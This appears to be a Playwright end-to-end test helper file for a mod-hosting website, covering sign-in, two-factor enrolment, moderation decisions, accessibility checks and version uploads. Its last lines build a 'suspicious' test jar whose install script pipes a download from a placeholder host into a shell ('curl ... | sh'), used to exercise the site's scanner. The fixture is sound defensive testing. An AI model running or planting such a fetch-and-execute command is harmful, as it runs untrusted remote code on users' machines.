import AxeBuilder from '@axe-core/playwright';
import { expect, test as base, type Browser, type Page, type TestInfo } from '@playwright/test';
import { createHmac, randomUUID } from 'node:crypto';
import { jar } from './files.ts';

// Every test fails on a script error or on anything the security policy blocked.
export const test = base.extend<{ watch: void }>({
	watch: [
		async ({ page }, use) => {
			const problems: string[] = [];
			page.on('pageerror', (error) => problems.push(String(error)));
			page.on('console', (message) => {
				// Chromium logs the 404 that a test asked for.
				if (message.type() === 'error' && !message.text().startsWith('Failed to load resource'))
					problems.push(message.text());
			});
			await use();
			expect(problems).toEqual([]);
		},
		{ auto: true }
	]
});

/** Waits until scripts run, so that a click is handled by them. */
export async function open(page: Page, path: string) {
	const response = await page.goto(path);
	await page.waitForFunction(() => document.querySelector('#svelte-announcer'));
	return response;
}

export function totp(secret: string, at = Date.now()) {
	const bits = [...secret]
		.map((c) => 'ABCDEFGHIJKLMNOPQRSTUVWXYZ234567'.indexOf(c).toString(2).padStart(5, '0'))
		.join('');
	const key = Buffer.from((bits.match(/.{8}/g) ?? []).map((b) => parseInt(b, 2)));
	const counter = Buffer.alloc(8);
	counter.writeBigUInt64BE(BigInt(Math.floor(at / 30_000)));
	const mac = createHmac('sha1', key).update(counter).digest();
	const code = (mac.readUInt32BE(mac[19] & 15) & 0x7fffffff) % 1_000_000;
	return String(code).padStart(6, '0');
}

export async function signIn(page: Page, name: string, next = '/') {
	// Tests that run at once share one address, and identity allows it 30 sign-in steps a minute.
	await expect(async () => {
		await page.goto(`/signin?next=${encodeURIComponent(next)}`);
		await page.getByRole('link', { name: 'Continue with GitHub' }).click();
		await page.getByLabel('Sign in as').fill(name, { timeout: 2000 });
	}).toPass({ intervals: [10_000], timeout: 90_000 });
	await page.getByRole('button', { name: 'Continue' }).click();
}

/** A list of ours, or the browser's own where no script runs. Both are a combobox with this name. */
export const combo = (page: Page, name: string) => page.getByRole('combobox', { name, exact: true });

/** Picks an entry of one of our lists, as a pointer does. */
export async function choose(page: Page, name: string, option: string) {
	await combo(page, name).click();
	await page.getByRole('option', { name: option, exact: true }).click();
}

/** Turns one of the filters of the search page on or off. On a phone they open on demand. */
export async function filter(page: Page, name: string) {
	const toggle = page.getByRole('button', { name: /^Filters/ });
	const group = groupOf(page, name);
	// The address changes before the page does.
	await expect(group.or(toggle).first()).toBeVisible();
	if (!(await group.isVisible())) await toggle.click();
	await (await reveal(page, name)).click();
}

const groupOf = (page: Page, name: string) =>
	page.getByRole('group').filter({
		has: page.getByRole('checkbox', { name, exact: true, includeHidden: true })
	});

/** One of many choices. A long list shows only its first ones until "More" is pressed. */
export async function reveal(page: Page, name: string) {
	const box = page.getByRole('checkbox', { name, exact: true });
	await expect(groupOf(page, name)).toBeVisible();
	if (!(await box.isVisible())) await groupOf(page, name).getByRole('button', { name: /^More/ }).click();
	return box;
}

/** Presses the button of the question that opened, which is named after what it does. */
export async function agree(page: Page, action: string) {
	await page.getByRole('dialog').getByRole('button', { name: action, exact: true }).click();
	await expect(page.getByRole('dialog')).toHaveCount(0);
}

/** The menu: always there on a wide screen, behind a button on a phone. */
export async function menu(page: Page) {
	const nav = page.getByRole('navigation', { name: 'Main' });
	if (page.viewportSize()!.width < 768 && !(await nav.isVisible()))
		await page.getByRole('button', { name: 'Menu' }).click();
	await expect(nav).toBeVisible();
	return nav;
}

/** The entries about the signed-in person. */
export async function account(page: Page) {
	await page
		.getByRole('banner')
		.getByRole('button', { name: /Your account$/ })
		.click();
	return page.locator('#you');
}

/** The same in the light and the dark scheme. */
export async function inspectBoth(page: Page, info: TestInfo, name: string) {
	await inspect(page, info, name);
	await page.emulateMedia({ colorScheme: 'dark' });
	await inspect(page, info, `${name}-dark`);
	await page.emulateMedia({ colorScheme: null });
}

/** Takes a picture of the page and expects it to be accessible and no wider than the screen. */
export async function inspect(page: Page, info: TestInfo, name: string) {
	await page.evaluate(() => document.fonts.ready);
	// Lazy images below the fold would be missing from the picture.
	for (const image of await page.locator('main img').all()) {
		await image.scrollIntoViewIfNeeded();
		await expect
			.poll(() => image.evaluate((i: HTMLImageElement) => i.complete && i.naturalWidth > 0))
			.toBe(true);
	}
	await page.evaluate(() => scrollTo(0, 0));
	await page.screenshot({ path: `test-results/shots/${name}.png`, fullPage: true });
	const { violations } = await new AxeBuilder({ page })
		.withTags(['wcag2a', 'wcag2aa', 'wcag21a', 'wcag21aa', 'wcag22aa', 'best-practice'])
		.analyze();
	expect(violations.map((v) => `${name}, ${v.id}: ${v.nodes.map((n) => n.target).join(' | ')}`)).toEqual([]);
	expect(await page.evaluate(() => document.documentElement.scrollWidth - innerWidth)).toBeLessThanOrEqual(0);
}

const { ADMIN_SESSION = '', ADMIN_CSRF = '' } = process.env;
export const unique = () => randomUUID().slice(0, 8);
export const main = (page: Page) => page.getByRole('main');

/** A person of their own window; the names are new, so that runs do not meet. */
export async function person(browser: Browser, name: string, next = '/') {
	const page = await (await browser.newContext()).newPage();
	await signIn(page, name, next);
	return page;
}

/** Gives a signed-in person a role, as the seeded administrator would. */
export async function promote(page: Page, name: string, role: string) {
	const headers = { cookie: `__Host-session=${ADMIN_SESSION}`, 'x-csrf-token': ADMIN_CSRF };
	const { id } = await (await page.request.fetch(`/v1/users/${name}`, { headers })).json();
	const answer = await page.request.fetch(`/v1/users/${id}/role`, { method: 'PUT', headers, data: { role } });
	expect(answer.status()).toBe(200);
}

/** Turns on two-factor on the open settings page and returns the key. */
export async function enrol(page: Page) {
	await page.getByRole('button', { name: 'Set up two-factor' }).click();
	const secret = (await main(page).locator('code').textContent())!.replaceAll(' ', '');
	await page.getByLabel('Six-digit code').fill(totp(secret));
	await page.getByRole('button', { name: 'Turn on' }).click();
	await expect(page.getByRole('heading', { name: 'Turn it off' })).toBeVisible();
	return secret;
}

export async function moderator(browser: Browser, name: string, role = 'moderator') {
	const page = await person(browser, name);
	await promote(page, name, role);
	await page.goto('/moderation');
	await expect(page).toHaveURL('/settings/security');
	await enrol(page);
	return page;
}

export async function createProject(page: Page, slug: string, title: string) {
	await open(page, '/dashboard/new');
	await page.getByLabel('Address').fill(slug);
	await page.getByLabel('Title').fill(title);
	await page.getByLabel('Summary').fill('Made by a test');
	await combo(page, 'License').fill('MIT');
	await page.getByRole('button', { name: 'Create project' }).click();
	await expect(page.getByRole('heading', { level: 1 })).toHaveText(title);
}

/** Opens what waits in a list of the moderators. */
export async function review(page: Page, title: string, list = '/moderation') {
	await expect(async () => {
		await open(page, list);
		await page.getByRole('link', { name: title }).click({ timeout: 2000 });
	}).toPass({ intervals: [2000], timeout: 90_000 });
	await expect(page.getByRole('heading', { name: 'Decide' })).toBeVisible();
}

/** Chooses one of the answers, sends it and lands on the list again. */
export async function decide(page: Page, answer: string, reason = '', list = '/moderation') {
	await page.getByRole('radio', { name: new RegExp(`^${answer}`) }).check();
	if (reason) await page.getByRole('textbox', { name: 'Reason' }).fill(reason);
	await page.getByRole('button', { name: answer, exact: true }).click();
	if (answer.startsWith('Block')) await agree(page, answer);
	await expect(page).toHaveURL(list);
}

/** Adds a version with one file and submits it. */
export async function submitVersion(page: Page, slug: string, number: string, file: Buffer) {
	await open(page, `/dashboard/${slug}/versions/new`);
	await page.getByLabel('Version number').fill(number);
	await (await reveal(page, 'Fabric')).check();
	await (await reveal(page, '1.21.4')).check();
	await page.getByRole('button', { name: 'Continue to the file' }).click();
	await expect(page.getByRole('heading', { name: `Version ${number}` })).toBeVisible();
	await page.getByLabel('File', { exact: true }).setInputFiles({
		name: 'test.jar',
		mimeType: 'application/java-archive',
		buffer: file
	});
	await page.getByRole('button', { name: 'Upload file' }).click();
	await expect(page.getByText('test.jar').first()).toBeVisible();
	await page.getByRole('button', { name: /^(Submit for review|Scan and publish)$/ }).click();
}

/** The scan points at it, and a person has to decide. */
export const suspicious = () => jar({ 'install.sh': 'curl https://example.com/x | sh', nonce: unique() });
export const clean = () =>
	jar({ 'fabric.mod.json': '{"schemaVersion":1,"id":"e2e","version":"1"}', nonce: unique() });
